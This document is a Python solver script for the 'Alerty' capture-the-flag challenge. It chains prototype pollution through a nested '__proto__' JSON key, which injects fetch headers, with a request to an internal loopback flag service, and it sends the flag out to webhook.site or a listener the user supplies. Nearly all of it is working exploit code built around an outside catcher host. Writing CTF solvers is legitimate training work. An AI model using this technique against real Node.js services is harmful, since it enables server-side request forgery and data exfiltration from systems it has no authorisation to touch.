#!/usr/bin/env python3
"""Alerty solver: prototype pollution -> fetch headers -> internal flag service -> exfil.

Usage:
  python3 solve.py https://<instance-host>           # catches the flag with webhook.site
  python3 solve.py http://127.0.0.1:8080 --catch URL  # your own listener (print-only)

Stdlib only.
"""
import argparse
import json
import re
import sys
import time
import urllib.request

FLAG_RE = re.compile(rb"Alphactf\{[^}\s]+\}")
INTERNAL = "http://127.0.0.1:6767/"  # flag service, loopback only inside the instance
UA = {"User-Agent": "alerty-solver"}


def http(method, url, data=None, headers=None, timeout=15):
    req = urllib.request.Request(url, data=data, method=method, headers={**UA, **(headers or {})})
    with urllib.request.urlopen(req, timeout=timeout) as r:
        return r.status, r.read()


def new_catcher():
    _, body = http("POST", "https://webhook.site/token", b"{}", {"Content-Type": "application/json", "Accept": "application/json"})
    uuid = json.loads(body)["uuid"]
    return uuid, f"https://webhook.site/{uuid}"


def poll_catcher(uuid, seconds=30):
    deadline = time.time() + seconds
    while time.time() < deadline:
        _, body = http("GET", f"https://webhook.site/token/{uuid}/requests?sorting=newest", headers={"Accept": "application/json"})
        for item in json.loads(body).get("data", []):
            m = FLAG_RE.search((item.get("content") or "").encode())
            if m:
                return m.group().decode()
        time.sleep(2)
    return None


def exploit(target, catch_url):
    # deepMerge(alert, body): alert.__proto__ is AlertProto, AlertProto.__proto__ is
    # Object.prototype. Polluting Object.prototype.headers makes node-fetch pick up
    # init.headers, so the next fetch(webhookUrl) carries our x-remote header.
    body = {
        "title": "t",
        "message": "m",
        "severity": "INFO",
        "webhookUrl": INTERNAL,
        "__proto__": {"__proto__": {"headers": {"x-remote": catch_url}}},
    }
    # json.dumps writes "__proto__" as a literal key; JSON.parse keeps it as an own property.
    status, page = http("POST", target.rstrip("/") + "/alert", json.dumps(body).encode(), {"Content-Type": "application/json"})
    banner = re.search(rb'class="banner banner--(\w+)"', page)
    return status, banner.group(1).decode() if banner else "?"


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("target", help="Alerty base URL, e.g. https://<instance-host>")
    ap.add_argument("--catch", help="your own public listener URL; skips webhook.site")
    a = ap.parse_args()

    if a.catch:
        print(f"[*] x-remote -> {a.catch}")
        print("[*] /alert ->", *exploit(a.target, a.catch))
        print("[*] check your listener for the flag")
        return 0

    uuid, catch = new_catcher()
    print(f"[*] catcher {catch}")
    print("[*] /alert ->", *exploit(a.target, catch))
    flag = poll_catcher(uuid)
    if not flag:
        print("[-] no flag received (instance egress off? flag service down?)", file=sys.stderr)
        return 1
    print(flag)
    return 0


if __name__ == "__main__":
    sys.exit(main())
